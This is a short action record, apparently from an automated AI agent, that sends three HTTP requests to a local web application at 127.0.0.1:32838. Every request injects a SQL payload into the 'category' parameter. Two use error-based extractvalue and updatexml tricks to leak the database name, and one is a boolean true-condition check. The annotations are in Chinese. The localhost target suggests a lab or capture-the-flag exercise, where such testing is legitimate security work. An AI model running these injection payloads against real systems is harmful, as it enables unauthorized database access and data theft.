# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"err_extract_db","params":{"query":{"category":"Tech' AND extractvalue(1,concat(0x7e,(SELECT database())))-- -"},"regexp-match":"XPATH|Error","timeout":10,"url":"http://127.0.0.1:32838/"},"reason":"extractvalue 报错提取库名","tool_name":"do_http_request"},{"identifier":"err_updatexml_db","params":{"query":{"category":"Tech' AND updatexml(1,concat(0x7e,(SELECT database())),1)-- -"},"regexp-match":"XPATH|Error","timeout":10,"url":"http://127.0.0.1:32838/"},"reason":"updatexml 报错提取库名","tool_name":"do_http_request"},{"identifier":"boolean_tech","params":{"query":{"category":"Tech' AND 1=1-- -"},"regexp-match":"\u003ch2\u003e|No posts","timeout":10,"url":"http://127.0.0.1:32838/"},"reason":"布尔注入对照（真）","tool_name":"do_http_request"}],"identifier":"sqli_error_based"}
```

